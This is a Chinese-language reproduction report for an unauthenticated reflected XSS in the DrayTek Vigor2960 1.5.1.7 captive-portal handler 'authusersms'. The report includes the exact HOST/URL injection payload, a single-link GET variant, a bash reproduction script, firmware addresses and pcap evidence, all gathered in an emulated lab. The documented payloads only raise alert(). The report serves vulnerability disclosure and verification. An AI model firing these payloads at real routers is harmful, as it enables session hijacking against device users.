# VULN-authusersms-reflected-xss —— DrayTek Vigor2960 1.5.1.7 未认证 `action=authusersms` 的 `HOST` / `URL` 反射型 XSS（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `authusersms` 处理器（vaddr 0x1cea8）。门户启用（`general_conf.base.status=enable`）时无需会话；它把 `HOST` 与 `URL` 不经任何 HTML 转义地拼进 0x1d2fc 的 `snprintf(buf, 0x800, "%s/portal/index.html?rtick=%lu&phonenumber=%s&url=%s", HOST, ...)`，再由 0x1d340 输出 `<meta http-equiv="refresh" content="0;url=%s">`。双引号闭合 `content` 属性、`>` 结束 `<meta>` 标签，后续标记成为独立元素
- 触发：未认证 POST `/cgi-bin/mainfunction.cgi`，`action=authusersms&formuserphonenumber=base64(12345678)&custom1=a&custom2=b&custom3=c&URL=http://example.com/&HOST=http://a"><script>alert("RV-2c60293ccbb45c8f85375c10")</script>&rtick=1`
- 可观察现象（对照 → 触发，HTML 解析器结果）：
  - 对照（`HOST=http://example.com/`）：HTTP 200 `Content-type: text/html`，347 字节；解析出的元素只有 `html/head/meta×4/title`，**没有 `<script>`**，也没有 `on*` 属性
  - 触发（HOST 注入）：HTTP 200，391 字节；解析出独立 `<script>` 元素，数据为 `alert("RV-2c60293ccbb45c8f85375c10")`；`<meta http-equiv="refresh">` 的 `content` 属性被截断为 `0;url=http://a`
  - 触发 2（URL 注入）：独立 `<script>` 元素，数据 `alert("...2")`
  - 触发 3（GET 单链接）：独立 `<script>` 元素，数据 `alert("...3")`
  - 上下文（门户 `status=disable`）：HTTP 500（369 字节 lighttpd 错误页），无反射标记
- 证据（本目录）：
  - `evidence/VULN-authusersms-reflected-xss.pcap` —— 66 帧真实 dumpcap 抓包（sha256 `68fe36ed6ad0e1f893fa1a069b8f6d2e8f9b57c667f6ea96f6c54c8ef6e41858`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-authusersms-reflected-xss.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 前置条件：门户启用（`general_conf.base.status=enable`，出厂为 `disable`，此时状态闸拦住、无反射）。PoC 自己通过容器内 `uci` 设为 `enable`（幂等）
- 无需任何会话或口令；GET 查询串同样触发（一个链接即可）
- 注入的 script 文本内嵌本次运行 nonce，绑定抓包与运行
- 响应头：`Content-type: text/html`、`X-Frame-Options: SAMEORIGIN`、`Cache-Control: no-cache, max-age=7200`、`Server: DWS`，**没有 `Content-Security-Policy`**
- 判定是结构性验证（Python `html.parser` 解析响应 HTML），没有真实浏览器
- 不在本报告范围：`authuser` 的 URL 反射（其编码器 0xaf28 把 `"`、`<` 等转义，hunt 已判为不可利用）；真实受害者浏览器状态；`HOST`/`URL` 开放重定向行为

## 3. 复现环境

- 固件：DrayTek Vigor2960 `1.5.1.7_Beta`（revision 8229）；镜像 `draytek-vigor2960:1.5.1.7`
- 架构：ARM 32-bit（qemu-user 仿真），vendor lighttpd（mod_cgi 调 `mainfunction.cgi`，chroot `/fw`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 draytek-vigor2960:1.5.1.7`（本次实际用容器 `vigor2960-rv3`、宿主端口 18123，抓包 filter `tcp port 18123`）
- 容器内改动（PoC 幂等自备）：`uci set general_conf.base.status=enable; uci commit general_conf`

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
     "$PROJ/poc/vuln-authusersms-reflected-xss.py" \
     --target http://127.0.0.1:18096 --cve VULN-authusersms-reflected-xss \
     --project "$PROJ" --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-authusersms-reflected-xss.py --target http://127.0.0.1:18096`
（`REPRO_NONCE` 由 `repro-verify.sh` 注入；PoC 把它放进每个请求的 `X-Repro-Nonce` 头，并作为注入脚本的 `alert("...")` 实参）。
本次实际运行：容器 `vigor2960-rv3`，`--target http://127.0.0.1:18123`，抓包 filter `tcp port 18123`。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-authusersms-reflected-xss.pcap`，66 帧，sha256 `68fe36ed6ad0e1f893fa1a069b8f6d2e8f9b57c667f6ea96f6c54c8ef6e41858`
- 本次运行 nonce：`RV-2c60293ccbb45c8f85375c10`（见 `MANIFEST.json`；PCAP 里可检索到 12 处，含请求头 `X-Repro-Nonce` 与请求/响应中的 `alert("RV-...")` 负载）；`verified_at`：`2026-12-22T04:20:16Z`（见 `MANIFEST.json`）
- 抓包溯源（`evidence/MAP.tsv` 行）：iface=`any`，filter=`tcp port 18123`，started_at=`2026-12-22T04:19:19Z`，stopped_at=`2026-12-22T04:19:41Z`，tag=`rv-VULN-authusersms-reflected-xss-1797913159-2557019`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-2c60293ccbb45c8f85375c10`
- 复核：`capinfos evidence/VULN-authusersms-reflected-xss.pcap`；`grep -a 'RV-2c60293ccbb45c8f85375c10' evidence/VULN-authusersms-reflected-xss.pcap`
- 逐流摘要（`tshark -r evidence/VULN-authusersms-reflected-xss.pcap -Y 'http.request.method' -T fields -e frame.number -e http.request.method -e http.request.uri`）：

| 帧 | 请求 | 响应 |
|---|---|---|
| 6 | POST `/cgi-bin/mainfunction.cgi`（对照：benign HOST/URL） | 10: 200，347 B |
| 20 | POST（触发 1：HOST 注入 `<script>`） | 24: 200，391 B |
| 34 | POST（触发 2：URL 注入 `<script>`） | 38: 200，392 B |
| 46 | GET `/cgi-bin/mainfunction.cgi?action=authusersms&...&HOST=http%3A%2F%2Fc%22%3E%3Cscript%3E...`（触发 3：单链接） | 50: 200，392 B |
| 60 | POST（上下文：门户 `status=disable` + 注入 HOST） | 62: 500，369 B |

### 5.2 关键响应 / 响应头

- 对照响应：HTTP 200，`Content-type: text/html`，347 字节；HTML 解析：`html, head, meta×4, title`，`scripts=[]`，无 `on*` 属性
- 触发 1 响应（HOST 注入）：HTTP 200，391 字节；响应头 `X-Frame-Options: SAMEORIGIN`、`Content-type: text/html`、`Transfer-Encoding: chunked`、`Server: DWS`，无 CSP；正文片段 `<meta http-equiv="refresh" content="0;url=http://a"><script>alert("RV-2c60293ccbb45c8f85375c10")</script>/portal/index.html?...`；解析结果：独立 `<script>` 元素，数据 `alert("RV-2c60293ccbb45c8f85375c10")`，`meta refresh` 的 content 属性值 = `0;url=http://a`
- 触发 2（URL 注入）/ 触发 3（GET）：解析结果同样是独立 `<script>` 元素
- 上下文（门户 `status=disable`）：HTTP 500，369 字节 lighttpd 错误页，解析无 `<script>`

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 前提 | `uci get general_conf.base.status` | `enable`（PoC 幂等设置） | `enable` |
| 对照 | benign `HOST=http://example.com/` | 200 text/html，无 `<script>`、无 `on*` | 200 347 B，`scripts=[]`、`events=[]` |
| 触发 1 | `HOST=http://a"><script>alert("<nonce>")</script>` | 解析出独立 `<script>`，meta 属性被截断 | 200 391 B，`scripts=['alert("RV-2c60293ccbb45c8f85375c10")']`，content=`0;url=http://a` |
| 触发 2 | `URL=http://b"><script>...` | 同触发 1（经 URL） | 200 392 B，独立 `<script>` |
| 触发 3 | GET 查询串（单链接） | 同触发 1 | 200 392 B，独立 `<script>` |
| 上下文 | 门户 `status=disable` + 注入 HOST | 状态闸拦截，无反射标记 | 500 369 B，`scripts=[]` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真里验证，未上真机，未测其它固件版本
- 没有启动真实浏览器：判定基于 Python `html.parser` 对响应 HTML 的解析（注入的 `<script>` 成为独立元素、对照无 `<script>`/`on*`），属结构性验证
- 只用了无害 `alert(...)` 负载；未执行窃取 Cookie、发起同源请求等后续利用
- 没有测 CSP（本响应无 CSP）、浏览器解析差异等
- 同 handler 在 HOST 无 scheme 时的空指针崩溃另见 `VULN-authusersms-null-deref`（本 PoC 的负载都带 `http://` 以避开该崩溃，两问题分开）
- hunt 阶段的封存事件在 `../draytek_vigor2960_1.5.1.7_build/hunt/findings/VULN-authusersms-reflected-xss.md`，与本复现交付互相独立

## 8. 参考

- `mainfunction.cgi` handler `authusersms` vaddr 0x1cea8；状态闸 0x1cfb4；cgiGetValue `HOST` 0x1cf44、`URL` 0x1cf34；反射 `snprintf` 0x1d2fc（模板 0x36b04）与 `printf` 0x1d340（模板 0x36bf4）；`Content-type` 字符串 0x33fa4
- 相关缺陷：`VULN-authusersms-null-deref`（同 handler 无 scheme HOST 的崩溃）；CVE-2020-14993（`formuserphonenumber` 栈溢出，<1.5.1.1，不同弱点）
